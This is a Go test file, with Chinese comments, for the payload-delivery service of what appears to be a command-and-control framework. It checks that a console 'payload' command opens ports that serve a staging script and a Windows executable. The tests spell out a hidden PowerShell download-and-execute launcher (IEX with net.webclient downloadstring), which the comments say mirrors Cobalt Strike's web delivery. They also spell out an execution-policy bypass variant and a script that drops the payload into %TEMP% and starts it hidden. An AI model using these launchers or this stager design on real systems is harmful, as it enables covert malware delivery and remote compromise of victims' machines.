package main

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"strings"
	"sync"
	"testing"
	"time"

	"xuantong/sdk/workersdk"
)

// fakePayloadCompiler 是下载服务的测试替身：不依赖 Go 工具链与 beacon 源码树。
type fakePayloadCompiler struct {
	mu      sync.Mutex
	payload *stagedPayload
	err     error
	calls   int
}

func (f *fakePayloadCompiler) buildStagerPayload(context.Context) (*stagedPayload, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.calls++
	if f.err != nil {
		return nil, f.err
	}
	if f.payload == nil {
		return nil, errors.New("fake payload 未设置")
	}
	return f.payload, nil
}

func (f *fakePayloadCompiler) setPayload(p *stagedPayload) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.payload = p
}

func (f *fakePayloadCompiler) callCount() int {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.calls
}

// newFakeStagedPayload 造一份固定字节的假载荷。
func newFakeStagedPayload(content string) *stagedPayload {
	data := []byte(content)
	sum := sha256.Sum256(data)
	return &stagedPayload{
		filename:  "xt-beacon-windows-amd64.exe",
		data:      data,
		sha256:    hex.EncodeToString(sum[:]),
		sizeBytes: int64(len(data)),
	}
}

// newTestStager 在测试 service 上挂一个假编译器的下载服务。
func newTestStager(t *testing.T, publicHost string) (*service, *fakePayloadCompiler) {
	t.Helper()
	svc, _, _ := newTestService(t)
	fake := &fakePayloadCompiler{payload: newFakeStagedPayload("MZ-fake-stager-payload")}
	svc.stager = newStagerService(fake, publicHost, nil)
	return svc, fake
}

// freeTCPPort 申请一个当前空闲的本机端口（测试用；关闭后立即返回）。
func freeTCPPort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("申请空闲端口失败：%v", err)
	}
	port := ln.Addr().(*net.TCPAddr).Port
	_ = ln.Close()
	return port
}

// httpGet 对地址发一次 GET 并返回状态码与响应体。
func httpGet(t *testing.T, url string) (int, string) {
	t.Helper()
	client := &http.Client{Timeout: 5 * time.Second}
	rsp, err := client.Get(url)
	if err != nil {
		t.Fatalf("GET %s 失败：%v", url, err)
	}
	defer rsp.Body.Close()
	body, err := io.ReadAll(rsp.Body)
	if err != nil {
		t.Fatalf("读取响应失败：%v", err)
	}
	return rsp.StatusCode, string(body)
}

// TestPayloadStartServesScriptAndPayload 校验下载服务的两条内存路由与上线指令。
func TestPayloadStartServesScriptAndPayload(t *testing.T) {
	svc, _ := newTestStager(t, "203.0.113.10")
	port := freeTCPPort(t)
	info, err := svc.stager.start(context.Background(), stagerOptions{
		port: port, bind: "127.0.0.1", host: "127.0.0.1",
	})
	if err != nil {
		t.Fatalf("开放下载端口失败：%v", err)
	}
	t.Cleanup(func() { _, _ = svc.stager.stop(0) })

	base := fmt.Sprintf("http://127.0.0.1:%d", port)
	if info.baseURL() != base {
		t.Fatalf("对外基地址不符：%q != %q", info.baseURL(), base)
	}
	if info.psPath != payloadDefaultScriptPath {
		t.Fatalf("缺省脚本路由应为 /a，实际 %q", info.psPath)
	}
	if !strings.HasSuffix(info.payloadPath, ".exe") || !strings.HasPrefix(info.payloadPath, "/") {
		t.Fatalf("载荷路由形状不符：%q", info.payloadPath)
	}

	// 上线脚本：下载到 %TEMP% 再隐藏拉起，且引用载荷路由。
	code, script := httpGet(t, base+info.psPath)
	if code != http.StatusOK {
		t.Fatalf("GET 脚本状态码 %d", code)
	}
	for _, want := range []string{
		"$env:TEMP",
		"(New-Object Net.WebClient).DownloadFile('" + base + info.payloadPath + "'",
		"cmd /c $c",
		"start /b",
	} {
		if !strings.Contains(script, want) {
			t.Fatalf("上线脚本缺少 %q：%s", want, script)
		}
	}

	// 载荷路由：逐字节一致。
	code, body := httpGet(t, base+info.payloadPath)
	if code != http.StatusOK {
		t.Fatalf("GET 载荷状态码 %d", code)
	}
	if body != "MZ-fake-stager-payload" {
		t.Fatalf("载荷字节不符：%q", body)
	}

	// 未知路由 404，非 GET 405。
	if code, _ := httpGet(t, base+"/not-exist"); code != http.StatusNotFound {
		t.Fatalf("未知路由应 404，实际 %d", code)
	}
	rsp, err := http.Post(base+info.psPath, "text/plain", strings.NewReader("x"))
	if err != nil {
		t.Fatalf("POST 请求失败：%v", err)
	}
	_ = rsp.Body.Close()
	if rsp.StatusCode != http.StatusMethodNotAllowed {
		t.Fatalf("非 GET 应 405，实际 %d", rsp.StatusCode)
	}

	// status / stop。
	status, err := svc.stager.status()
	if err != nil || !strings.Contains(status, "运行中（共 1 个）") || !strings.Contains(status, "请求计数：4") {
		t.Fatalf("status 输出不符：%q %v", status, err)
	}
	if msg, err := svc.stager.stop(0); err != nil || !strings.Contains(msg, "已关闭全部") {
		t.Fatalf("stop 输出不符：%q %v", msg, err)
	}
	if status, err := svc.stager.status(); err != nil || !strings.Contains(status, "未启动") {
		t.Fatalf("stop 后 status 输出不符：%q %v", status, err)
	}
	// 端口已释放：再 bind 同一端口应当成功。
	ln, err := net.Listen("tcp", fmt.Sprintf("127.0.0.1:%d", port))
	if err != nil {
		t.Fatalf("关闭后端口未释放：%v", err)
	}
	_ = ln.Close()
}

// TestPayloadConsoleCommand 走一遍控制台入口：开放端口 → 返回上线指令 → list/status → stop。
func TestPayloadConsoleCommand(t *testing.T) {
	svc, _ := newTestStager(t, "127.0.0.1")
	port := freeTCPPort(t)
	ctx := context.Background()

	out, err := svc.consolePayload(ctx, []string{
		fmt.Sprintf("%d", port), "--bind", "127.0.0.1", "--host=127.0.0.1",
	})
	if err != nil {
		t.Fatalf("payload 命令失败：%v", err)
	}
	launcher := fmt.Sprintf(
		`powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://127.0.0.1:%d/a'))"`,
		port)
	for _, want := range []string{"payload 下载端口已开放", launcher, "sha256=", "payload list", "payload stop"} {
		if !strings.Contains(out, want) {
			t.Fatalf("payload 输出缺少 %q：\n%s", want, out)
		}
	}

	list, err := svc.consolePayload(ctx, []string{"list"})
	if err != nil || !strings.Contains(list, fmt.Sprintf("端口 %d", port)) ||
		!strings.Contains(list, fmt.Sprintf("http://127.0.0.1:%d/a", port)) ||
		!strings.Contains(list, launcher) {
		t.Fatalf("payload list 输出不符：%q %v", list, err)
	}
	status, err := svc.consolePayload(ctx, []string{"status"})
	if err != nil || !strings.Contains(status, fmt.Sprintf("127.0.0.1:%d", port)) {
		t.Fatalf("payload status 输出不符：%q %v", status, err)
	}
	stop, err := svc.consolePayload(ctx, []string{"stop"})
	if err != nil || !strings.Contains(stop, "已关闭全部") {
		t.Fatalf("payload stop 输出不符：%q %v", stop, err)
	}
	// 幂等关闭。
	if _, err := svc.consolePayload(ctx, []string{"stop"}); err != nil {
		t.Fatalf("重复 stop 应当幂等成功：%v", err)
	}
	// 未启动时 status / list 给出说明而不是报错。
	if status, err := svc.consolePayload(ctx, []string{"status"}); err != nil || !strings.Contains(status, "未启动") {
		t.Fatalf("未启动 status 不符：%q %v", status, err)
	}
	if list, err := svc.consolePayload(ctx, []string{"list"}); err != nil || !strings.Contains(list, "没有已开启") {
		t.Fatalf("未启动 list 不符：%q %v", list, err)
	}
}

// TestPayloadConsoleErrors 校验参数错误都是业务失败（可读 error，不是 panic）。
func TestPayloadConsoleErrors(t *testing.T) {
	svc, _ := newTestStager(t, "203.0.113.10")
	ctx := context.Background()
	cases := [][]string{
		nil,
		{},
		{"abc"},
		{"0"},
		{"65536"},
		{"18080", "--bogus"},
		{"18080", "--host"},
		{"status", "extra"},
		{"list", "extra"},
		{"stop", "abc"},
		{"stop", "1", "2"},
		{"rebuild", "extra"},
		{"18080", "--bind", "not-an-ip"},
		{"18080", "--host", "1.2.3.4:80"},
		{"18080", "--path", "a"},
		{"18080", "--path", "/"},
		{"18080", "--path", "/../etc/passwd"},
		{"18080", "--allow", "not-an-ip"},
	}
	for _, args := range cases {
		if _, err := svc.consolePayload(ctx, args); err == nil {
			t.Fatalf("参数 %v 应当报错", args)
		}
	}
	// 没有服务时关闭任意端口：幂等提示，不是错误。
	if out, err := svc.consolePayload(ctx, []string{"stop", "18081"}); err != nil || !strings.Contains(out, "未启动") {
		t.Fatalf("无服务时 stop 应幂等提示：%q %v", out, err)
	}
	// 有服务时关闭不存在的端口：可读失败（不是静默成功，也不是 panic）。
	startPort := freeTCPPort(t)
	if _, err := svc.consolePayload(ctx, []string{
		fmt.Sprintf("%d", startPort), "--bind", "127.0.0.1", "--host", "127.0.0.1",
	}); err != nil {
		t.Fatalf("准备运行中服务失败：%v", err)
	}
	t.Cleanup(func() { _, _ = svc.stager.stop(0) })
	missingPort := freeTCPPort(t)
	if _, err := svc.consolePayload(ctx, []string{"stop", fmt.Sprintf("%d", missingPort)}); err == nil ||
		!strings.Contains(err.Error(), "没有运行中") {
		t.Fatalf("关闭不存在端口应给出可读原因：%v", err)
	}
	// 编译失败要透传可读原因，且不占端口（用独立实例避免命中已缓存的载荷）。
	failingSvc, _ := newTestStager(t, "127.0.0.1")
	failingSvc.stager.compiler = &fakePayloadCompiler{err: errors.New("工具链缺失")}
	if _, err := failingSvc.consolePayload(ctx, []string{fmt.Sprintf("%d", freeTCPPort(t))}); err == nil ||
		!strings.Contains(err.Error(), "工具链缺失") {
		t.Fatalf("编译失败原因未透传：%v", err)
	}
}

// TestPayloadStartValidationKeepsOldRun 校验参数非法时不会关掉正在运行的服务。
func TestPayloadStartValidationKeepsOldRun(t *testing.T) {
	svc, _ := newTestStager(t, "127.0.0.1")
	port := freeTCPPort(t)
	if _, err := svc.stager.start(context.Background(), stagerOptions{
		port: port, bind: "127.0.0.1", host: "127.0.0.1",
	}); err != nil {
		t.Fatalf("首次启动失败：%v", err)
	}
	t.Cleanup(func() { _, _ = svc.stager.stop(0) })

	if _, err := svc.stager.start(context.Background(), stagerOptions{
		port: port, bind: "not-an-ip", host: "127.0.0.1",
	}); err == nil {
		t.Fatal("非法监听地址应当报错")
	}
	if code, _ := httpGet(t, fmt.Sprintf("http://127.0.0.1:%d/a", port)); code != http.StatusOK {
		t.Fatalf("参数非法不应影响已运行的服务，状态码 %d", code)
	}
}

// TestPayloadMultiplePorts 校验多个下载端口可以并存，且关闭单个不影响其它端口。
func TestPayloadMultiplePorts(t *testing.T) {
	svc, fake := newTestStager(t, "127.0.0.1")
	firstPort := freeTCPPort(t)
	first, err := svc.stager.start(context.Background(), stagerOptions{
		port: firstPort, bind: "127.0.0.1", host: "127.0.0.1",
	})
	if err != nil {
		t.Fatalf("首次启动失败：%v", err)
	}
	secondPort := freeTCPPort(t)
	second, err := svc.stager.start(context.Background(), stagerOptions{
		port: secondPort, bind: "127.0.0.1", host: "127.0.0.1",
	})
	if err != nil {
		t.Fatalf("第二个端口启动失败：%v", err)
	}
	t.Cleanup(func() { _, _ = svc.stager.stop(0) })
	if first.port == second.port {
		t.Fatal("两个端口不应相同")
	}
	// 两个端口都可用（新端口不会关掉旧端口）。
	if code, _ := httpGet(t, first.baseURL()+first.psPath); code != http.StatusOK {
		t.Fatalf("旧端口应继续可用，状态码 %d", code)
	}
	if code, _ := httpGet(t, second.baseURL()+second.psPath); code != http.StatusOK {
		t.Fatalf("新端口应可用，状态码 %d", code)
	}
	// 载荷缓存复用：两个端口只编译一次。
	if got := fake.callCount(); got != 1 {
		t.Fatalf("载荷应只编译一次，实际 %d 次", got)
	}
	// 关闭第一个端口：第二个不受影响。
	if msg, err := svc.stager.stop(first.port); err != nil || !strings.Contains(msg, fmt.Sprintf("%d", first.port)) {
		t.Fatalf("stop 单端口输出不符：%q %v", msg, err)
	}
	if _, err := net.DialTimeout("tcp", fmt.Sprintf("127.0.0.1:%d", first.port), time.Second); err == nil {
		t.Fatal("已关闭的端口应当不可连接")
	}
	if code, _ := httpGet(t, second.baseURL()+second.psPath); code != http.StatusOK {
		t.Fatalf("另一个端口不应受关闭影响，状态码 %d", code)
	}
	// 列表只剩一个。
	list, err := svc.stager.list()
	if err != nil || strings.Contains(list, fmt.Sprintf("端口 %d ", first.port)) ||
		!strings.Contains(list, fmt.Sprintf("端口 %d ", second.port)) || !strings.Contains(list, "共 1 个") {
		t.Fatalf("list 剩余端口不符：%q %v", list, err)
	}
}

// TestPayloadSamePortIdempotentAndReplace 校验同端口重复执行幂等、参数变化则替换。
func TestPayloadSamePortIdempotentAndReplace(t *testing.T) {
	svc, fake := newTestStager(t, "127.0.0.1")
	port := freeTCPPort(t)
	ctx := context.Background()
	first, err := svc.stager.start(ctx, stagerOptions{
		port: port, bind: "127.0.0.1", host: "127.0.0.1", allow: []string{"10.0.0.0/8"},
	})
	if err != nil {
		t.Fatalf("启动失败：%v", err)
	}
	t.Cleanup(func() { _, _ = svc.stager.stop(0) })

	// 同参数重复执行：幂等复用（载荷路由不变、不重复编译）。
	again, err := svc.stager.start(ctx, stagerOptions{
		port: port, bind: "127.0.0.1", host: "127.0.0.1", allow: []string{"10.0.0.0/8"},
	})
	if err != nil || again.payloadPath != first.payloadPath {
		t.Fatalf("同参数重复启动应幂等复用：%+v %v", again, err)
	}
	if got := fake.callCount(); got != 1 {
		t.Fatalf("幂等复用不应重复编译，实际 %d 次", got)
	}
	// 名单外来源 403（确认第一份服务生效）。
	if code, _ := httpGet(t, first.baseURL()+first.psPath); code != http.StatusForbidden {
		t.Fatalf("名单外来源应 403，实际 %d", code)
	}

	// 同端口换来源白名单：替换该端口（旧服务关闭），新白名单立即生效。
	replaced, err := svc.stager.start(ctx, stagerOptions{
		port: port, bind: "127.0.0.1", host: "127.0.0.1", allow: []string{"127.0.0.1"},
	})
	if err != nil {
		t.Fatalf("同端口替换失败：%v", err)
	}
	if code, _ := httpGet(t, replaced.baseURL()+replaced.psPath); code != http.StatusOK {
		t.Fatalf("替换后名单内来源应放行，实际 %d", code)
	}
	list, err := svc.stager.list()
	if err != nil || !strings.Contains(list, "共 1 个") {
		t.Fatalf("同端口替换不应产生重复服务：%q %v", list, err)
	}
}

// TestPayloadAllowList 校验来源白名单（不在名单内一律 403）。
func TestPayloadAllowList(t *testing.T) {
	svc, _ := newTestStager(t, "127.0.0.1")
	port := freeTCPPort(t)
	info, err := svc.stager.start(context.Background(), stagerOptions{
		port: port, bind: "127.0.0.1", host: "127.0.0.1", allow: []string{"10.0.0.0/8"},
	})
	if err != nil {
		t.Fatalf("启动失败：%v", err)
	}
	t.Cleanup(func() { _, _ = svc.stager.stop(0) })
	if code, body := httpGet(t, info.baseURL()+info.psPath); code != http.StatusForbidden {
		t.Fatalf("名单外来源应 403，实际 %d：%s", code, body)
	}

	// 另一个端口：名单包含本机 + 网段，放行。
	port2 := freeTCPPort(t)
	info2, err := svc.stager.start(context.Background(), stagerOptions{
		port: port2, bind: "127.0.0.1", host: "127.0.0.1", allow: []string{"127.0.0.1", "192.168.0.0/16"},
	})
	if err != nil {
		t.Fatalf("第二次启动失败：%v", err)
	}
	if code, _ := httpGet(t, info2.baseURL()+info2.psPath); code != http.StatusOK {
		t.Fatalf("名单内来源应放行，实际 %d", code)
	}
}

// TestPayloadRebuildSwapsPayload 校验 rebuild 后所有运行中的端口立即返回新载荷。
func TestPayloadRebuildSwapsPayload(t *testing.T) {
	svc, fake := newTestStager(t, "127.0.0.1")
	port1 := freeTCPPort(t)
	port2 := freeTCPPort(t)
	info1, err := svc.stager.start(context.Background(), stagerOptions{
		port: port1, bind: "127.0.0.1", host: "127.0.0.1",
	})
	if err != nil {
		t.Fatalf("启动失败：%v", err)
	}
	info2, err := svc.stager.start(context.Background(), stagerOptions{
		port: port2, bind: "127.0.0.1", host: "127.0.0.1",
	})
	if err != nil {
		t.Fatalf("第二个端口启动失败：%v", err)
	}
	t.Cleanup(func() { _, _ = svc.stager.stop(0) })

	fake.setPayload(newFakeStagedPayload("MZ-new-payload"))
	out, err := svc.consolePayload(context.Background(), []string{"rebuild"})
	if err != nil || !strings.Contains(out, "已重新编译") || !strings.Contains(out, "热替换 2 个") {
		t.Fatalf("rebuild 失败：%q %v", out, err)
	}
	for _, info := range []*stagerInfo{info1, info2} {
		if _, body := httpGet(t, info.baseURL()+info.payloadPath); body != "MZ-new-payload" {
			t.Fatalf("rebuild 后端口 %d 载荷未更新：%q", info.port, body)
		}
	}
}

// TestPayloadLauncherShape 校验上线指令与 CS Scripted Web Delivery 同形。
func TestPayloadLauncherShape(t *testing.T) {
	run := &stagerRun{port: 18080, host: "203.0.113.10", psPath: "/a", payloadPath: "/deadbeef.exe"}
	want := `powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://203.0.113.10:18080/a'))"`
	if got := run.launcher(); got != want {
		t.Fatalf("上线指令不符：\n got %s\nwant %s", got, want)
	}
	info := stagerInfo{port: 18080, host: "203.0.113.10", psPath: "/a", payloadPath: "/deadbeef.exe"}
	if got := info.launcher(); got != want {
		t.Fatalf("快照上线指令不符：%s", got)
	}
	if !strings.Contains(info.launcherBypass(), "-exec bypass") {
		t.Fatalf("bypass 变体不符：%s", info.launcherBypass())
	}
	script := run.psScript()
	if strings.Contains(script, "PSK") || strings.Contains(script, "psk") {
		t.Fatalf("上线脚本不应包含 PSK：%s", script)
	}
	if strings.Contains(script, "\n") {
		t.Fatalf("上线脚本必须是单行（IEX 下载后直接执行）：%q", script)
	}
}

// TestParsePayloadOptions 校验参数解析（含 --flag=value 形态与 --allow 逗号分隔）。
func TestParsePayloadOptions(t *testing.T) {
	opt, err := parsePayloadOptions([]string{
		"18080", "--host", "10.0.0.5", "--bind=0.0.0.0", "--path=/x", "--allow", "10.0.0.0/8,192.168.1.1",
	})
	if err != nil {
		t.Fatalf("解析失败：%v", err)
	}
	if opt.port != 18080 || opt.host != "10.0.0.5" || opt.bind != "0.0.0.0" || opt.psPath != "/x" {
		t.Fatalf("解析结果不符：%+v", opt)
	}
	if len(opt.allow) != 2 || opt.allow[0] != "10.0.0.0/8" || opt.allow[1] != "192.168.1.1" {
		t.Fatalf("--allow 解析不符：%+v", opt.allow)
	}
	// 缺省值：监听 0.0.0.0、脚本路由 /a、载荷路由留空（启动时随机）。
	opt, err = parsePayloadOptions([]string{"18080"})
	if err != nil || opt.bind != payloadDefaultBind || opt.psPath != "" || opt.payloadPath != "" {
		t.Fatalf("缺省参数不符：%+v %v", opt, err)
	}
	if _, err := parsePayloadPort("0"); err == nil {
		t.Fatal("端口 0 应当非法")
	}
	if _, err := parsePayloadPort("65536"); err == nil {
		t.Fatal("端口 65536 应当非法")
	}
}

// TestConsoleCommandsIncludePayload 校验控制台命令集（含 payload）仍然合法。
func TestConsoleCommandsIncludePayload(t *testing.T) {
	svc, _ := newTestStager(t, "203.0.113.10")
	reg := consoleRegistry(t, svc)
	cmd, ok := reg.Lookup("payload")
	if !ok {
		t.Fatal("控制台命令集缺少 payload")
	}
	for _, want := range []string{"payload <端口>", "payload list", "payload stop"} {
		if !strings.Contains(cmd.Usage, want) {
			t.Fatalf("payload 用法行缺少 %q：%q", want, cmd.Usage)
		}
	}
	// help 由 SDK 执行器渲染，必须列出 payload。
	exec := workersdk.NewConsoleExecutor(reg, nil)
	res := exec.Exec(context.Background(), "help", "admin")
	if !res.OK || !strings.Contains(res.Output, "payload") {
		t.Fatalf("help 未列出 payload：%+v", res)
	}
}
